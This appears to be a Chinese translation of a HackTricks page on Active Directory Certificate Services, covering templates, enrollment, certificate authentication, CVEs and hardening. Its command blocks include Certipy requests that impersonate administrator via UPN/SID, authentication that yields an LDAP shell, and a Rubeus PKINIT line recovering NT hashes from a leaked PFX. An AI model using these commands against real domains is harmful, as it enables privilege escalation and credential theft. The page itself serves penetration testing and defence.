# <span class="translation-source-anchor" id="ad-certificates"></span>AD 证书

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>简介

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>证书的组成部分

- 证书的**使用者**表示其所有者。
- **公钥**与私钥配对，用于将证书关联到其合法所有者。
- 由 **NotBefore** 和 **NotAfter** 日期定义的**有效期**，标明证书的生效时长。
- 由证书颁发机构 (CA) 提供的唯一**序列号**用于标识每张证书。
- **颁发者**指颁发证书的 CA。
- **SubjectAlternativeName** 可为使用者指定其他名称，从而提高身份识别的灵活性。
- **基本约束**用于标明证书是用于 CA 还是终端实体，并定义使用限制。
- **扩展密钥用法 (EKU)** 通过对象标识符 (OID) 规定证书的具体用途，例如代码签名或电子邮件加密。
- **签名算法**指定用于签署证书的方法。
- 使用颁发者的私钥创建的**签名**可确保证书的真实性。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>特别注意事项

- **使用者备用名称 (SAN)** 可使证书适用于多个身份，这对于拥有多个域的服务器至关重要。必须采用安全的颁发流程，以避免攻击者操纵 SAN 规范进行冒充。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Active Directory (AD) 中的证书颁发机构 (CA)

AD CS 通过指定容器识别 AD 林中的 CA 证书，每个容器都承担独特的作用：<sup>[[4]](#references)</sup>

- **Certification Authorities** 容器存放受信任的根 CA 证书。
- **Enrolment Services** 容器列出企业 CA 及其证书模板。
- **NTAuthCertificates** 对象包含获准用于 AD 身份验证的 CA 证书。
- **AIA（颁发机构信息访问）** 容器通过中间 CA 证书和交叉 CA 证书协助验证证书链。

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>证书获取：客户端证书请求流程

1. 请求流程始于客户端查找企业 CA。
2. 生成公私钥对后，会创建 CSR，其中包含公钥和其他详细信息。
3. CA 会根据可用的证书模板评估 CSR，并依据模板权限颁发证书。
4. 批准后，CA 会使用其私钥对证书签名，然后将其返回给客户端。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>证书模板

这些模板在 AD 中定义，概述了颁发证书的设置和权限，包括允许的 EKU 以及注册或修改权限，对于管理证书服务的访问至关重要。<sup>[[4]](#references)</sup>

**模板架构版本很重要。** 旧版 **v1** 模板（例如内置的 **WebServer** 模板）缺少多项现代强制控制选项。**ESC15/EKUwu** 研究表明，对于 **v1 模板**，请求者可以在 CSR 中嵌入 **应用程序策略/EKU**，这些策略 **优先于**模板中配置的 EKU，从而仅凭注册权限即可获得客户端身份验证、注册代理， 或代码签名证书。优先使用 **v2/v3 模板**，删除或替换 v1 默认模板，并严格限定 EKU 的适用范围，使其符合预期用途。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>证书注册

证书注册流程由管理员发起，管理员**创建证书模板**，然后由企业证书颁发机构（CA）将其**发布**。这样，客户端便可使用该模板进行注册；具体做法是将模板名称添加到 Active Directory 对象的 `certificatetemplates` 字段中。<sup>[[4]](#references)</sup>

客户端要申请证书，必须获得**注册权限**。这些权限由证书模板和企业 CA 本身的安全描述符定义。必须在这两个位置都授予权限，申请才能成功。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>模板注册权限

这些权限通过访问控制项（ACE）指定，涵盖以下权限：<sup>[[4]](#references)</sup>

- **Certificate-Enrollment** 和 **Certificate-AutoEnrollment** 权限，各自对应特定的 GUID。
- **ExtendedRights**，允许所有扩展权限。
- **FullControl/GenericAll**，对模板拥有完全控制权。

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>企业 CA 注册权限

CA 的权限在其安全描述符中列出，可通过证书颁发机构管理控制台查看。某些设置甚至允许低权限用户远程访问，这可能带来安全隐患。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>其他颁发控制

可能会应用某些控制，例如：<sup>[[4]](#references)</sup>

- **管理员批准**：将申请设为待处理状态，直至证书管理员批准。
- **注册代理和授权签名**：指定 CSR 所需的签名数量以及必要的应用程序策略 OID。

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>申请证书的方法

可通过以下方式申请证书：<sup>[[4]](#references)</sup>

1. **Windows 客户端证书注册协议**（MS-WCCE），使用 DCOM 接口。
2. **ICertPassage 远程协议**（MS-ICPR），通过命名管道或 TCP/IP。
3. **证书注册 Web 界面**，需安装证书颁发机构 Web 注册角色。
4. **证书注册服务**（CES），与证书注册策略（CEP）服务配合使用。
5. **网络设备注册服务**（NDES）面向网络设备，使用简单证书注册协议（SCEP）。

Windows 用户还可以通过图形界面（`certmgr.msc` 或 `certlm.msc`）或命令行工具（`certreq.exe` 或 PowerShell 的 `Get-Certificate` 命令）申请证书。

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>证书身份验证

Active Directory（AD）支持证书身份验证，主要使用 **Kerberos** 和 **安全通道（Schannel）** 协议。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Kerberos 身份验证流程

在 Kerberos 身份验证流程中，用户申请票证授予票证（TGT）的请求使用该用户证书的**私钥**进行签名。域控制器会对该请求执行多项验证，包括检查证书的**有效性**、**证书链**和**吊销状态**。验证还包括确认该证书来自受信任的来源，并确认颁发者存在于 **NTAUTH 证书存储区**中。验证成功后，将颁发 TGT。AD 中的 **`NTAuthCertificates`** 对象位于：

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

它是建立证书身份验证信任的关键。<sup>[[4]](#references)</sup>

自 **KB5014754** 部署以来，现代 Kerberos 证书身份验证主要关注**映射强度**，而不只是 EKU。<sup>[[2]](#references)</sup>在强化后的林中：

- 仅包含 **UPN/DNS SAN** 的证书可能不再足以用于登录。
- KDC 优先采用**强绑定**，通常是 **SID 安全扩展**（`1.3.6.1.4.1.311.25.2`），或在 `altSecurityIdentities` 中配置的强显式映射。
- 如果证书缺少强映射，DC 会在兼容模式下记录 **Kdcsvc 事件 ID 39/41**，并在强制模式下拒绝身份验证。
- 在混合攻击路径中，**ESC9/ESC16** 之所以重要，是因为它们会从颁发的证书中移除 SID 扩展；随后，攻击者会依赖显式映射，或在攻击路径支持的情况下使用 SAN URL SID 格式。

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>安全通道（Schannel）身份验证

Schannel 用于建立安全的 TLS/SSL 连接。在握手过程中，客户端会出示证书；如果该证书通过验证， 即可授权访问。<sup>[[5]](#references)</sup>将证书映射到 AD 帐户时，可能会用到 Kerberos 的 **S4U2Self** 功能、证书的 **主题备用名称（SAN）** 等方法。<sup>[[4]](#references)</sup>

当 **PKINIT** 不可用时，Schannel 也是实际可行的备用方案。例如，如果域控制器没有合适的 **智能卡登录** 证书，`certipy auth`/PKINIT 工具可能无法获取 TGT，但同一证书仍可用于通过 **LDAPS** 或 **LDAP StartTLS** 进行身份验证和 LDAP 操作。

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>AD 证书服务枚举

可以通过 LDAP 查询枚举 AD 的证书服务，从而获取有关**企业证书颁发机构 (CA)** 及其配置的信息。任何经过域身份验证的用户无需特殊权限即可访问。<sup>[[4]](#references)</sup> 像 **[Certify](https://github.com/GhostPack/Certify)** 和 **[Certipy](https://github.com/ly4k/Certipy)** 这样的工具 用于在 AD CS 环境中进行枚举和漏洞评估。<sup>[[6]](#references)</sup>

使用这些工具的命令包括：

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Certify 枚举标志与使用 Rubeus 进行 PKINIT

以下 Certify 命令变体保留了各自不同的筛选条件和输出选项。<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus 也可以使用受密码保护的 PFX 证书进行 PKINIT 身份验证并请求 TGT。可选开关 `/getcredentials` 会请求 U2U 服务票证，并尝试恢复帐户 NT 哈希：<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

有关 ESC 特定的模板和 CA 滥用，请参阅 [AD CS 域权限提升](ad-certificates/domain-escalation.md)。

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>近期漏洞与安全更新（2022–2025）

| 年份 | ID / 名称 | 影响 | 要点 |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – “证书伪造” / ESC6 | 通过在 PKINIT 期间伪造计算机帐户证书实现*权限提升*。 | 修补程序已包含在 **2022 年 5 月 10 日**的安全更新中。审核和强映射控制通过 **KB5014754** 引入；环境现在应处于*完全强制*模式。  |
| 2023 | **CVE-2023-35350 / 35351** | AD CS Web Enrollment（certsrv）和 CES 角色中的*远程代码执行*漏洞。 | 公开的 PoC 有限，但易受攻击的 IIS 组件常在内部网络中暴露。请安装截至 **2023 年 7 月**补丁星期二发布的修补程序。  |
| 2024 | **CVE-2024-49019**——“EKUwu”／ESC15 | 对于 **v1 模板**，具有注册权限的请求者可以在 CSR 中嵌入优先级高于模板 EKU 的 **应用程序策略/EKU**，从而生成客户端身份验证、注册代理或代码签名证书。 | 截至 **2024 年 11 月 12 日**已修补。请替换或取代 v1 模板（例如默认的 WebServer 模板），将 EKU 限制为预期用途，并限制注册权限。 |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Microsoft 加固时间线（KB5014754）

Microsoft 引入了分三个阶段的部署流程（兼容性 → 审核 → 强制执行），以逐步淘汰 Kerberos 证书身份验证中的弱隐式映射。自 **2025 年 2 月 11 日**起，如果未设置 `StrongCertificateBindingEnforcement` 注册表值，域控制器将自动切换到**完全强制执行**模式。Microsoft 后来更新了时间线，使回退到兼容模式在 **2025 年 9 月 9 日**安全更新之前仍然可行。<sup>[[2]](#references)</sup>管理员应：

1. 为所有 DC 和 AD CS 服务器安装补丁（2022 年 5 月或之后发布）。
2. 在*审核*阶段监控事件 ID 39/41，查找弱映射。
3. 使用新的**SID 扩展**重新颁发客户端身份验证证书，或在强制执行阶段阻止弱映射之前配置强手动映射。

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>加固型林环境的运维说明

- 在 2025 年及之后的环境中，**仅有 ESC1/ESC6 已不足以说明全部情况**。如果你为另一个主体申请证书，通常还需要强映射凭据，例如 SID 扩展或显式映射。
- **ESC15（EKUwu）** 在未修补的环境中最有价值，因为它可以通过注入**应用程序策略**，将 **WebServer** 等无害的 **v1** 模板转变为能够用于身份验证或注册代理的证书。Kerberos PKINIT 仍会评估 EKU，但 **LDAP Schannel** 也会遵循应用程序策略，因此基于 LDAP 的滥用仍然值得关注。<sup>[[1]](#references)</sup>
- **ESC16** 是适用于整个 CA 的设置：如果 CA 全局禁用 SID 安全扩展，则每张已颁发的证书都会退回到较弱的映射行为，除非攻击链通过其他受支持的格式注入 SID。
- **ESC7 权限各不相同：** 授予 CA 的 `ManageCA` 权限可能允许更改 `EDITF_ATTRIBUTESUBJECTALTNAME2`（ESC6）等设置，而 `ManageCertificates` 则控制请求审批。即使同时存在 Allow，针对证书管理器权限的显式 Deny 也能阻止该审批途径；在串联设置和模板之前，应评估 CA 的有效 ACL。请参阅 [Microsoft 的 CA ACL 评估](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting)。

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>检测与加固增强

* **Defender for Identity AD CS 传感器（2023-2024）** 现可提供 ESC1-ESC8/ESC11 的安全状况评估，并生成实时警报，例如 *“向非域控制器颁发域控制器证书”*（ESC8）和 *“阻止使用任意应用程序策略进行证书注册”*（ESC15）。请确保所有 AD CS 服务器均已部署传感器，以便利用这些检测功能。<sup>[[3]](#references)</sup>
* 在所有模板上禁用或严格限制 **“在请求中提供”** 选项；优先使用明确指定的 SAN/EKU 值。
* 除非确有必要，否则请从模板中移除**任意用途**或**无 EKU**（可应对 ESC2 场景）。
* 对敏感模板（例如 WebServer / CodeSigning）要求**经理审批**或使用专用的注册代理工作流程。
* 将 Web 注册（`certsrv`）和 CES/NDES 终结点限制在可信网络内，或置于客户端证书身份验证之后。
* 强制使用 RPC 注册加密（`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`），以缓解 ESC11（RPC 中继）风险。此标志默认**已启用**，但通常会因旧版客户端而被禁用，从而重新引入中继风险。
* 保护基于 **IIS 的注册终结点**（CES/Certsrv）：尽可能禁用 NTLM，或要求使用 HTTPS + 扩展保护，以阻止 ESC8 中继攻击。

在运行 CA 的主机上评估 ESC11；该主机可能是域成员服务器，而非域控制器。读取活动 CA 在 `InterfaceFlags` 下的值，路径为 `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`；如果该值不可读或不存在，结果应视为未知，而不能据此证明 RPC 加密已禁用。`IF_ENFORCEENCRYPTICERTREQUEST` 位未设置只是一个配置线索；仍需有可访问的注册 RPC 终结点、可被诱导使用的凭据，以及可用的证书模板。对于 ESC8，仅有 HTTP NTLM 挑战并不足够：请确认存在可正常工作的注册终结点。

---

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [EKUwu：不只是另一个 AD CS ESC](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754：Windows 域控制器上的基于证书的身份验证变更](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [证书安全态势评估 - Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [认证的自有资产：滥用 Active Directory 证书服务](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [什么是 SSL/TLS 客户端身份验证？它如何运作？](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
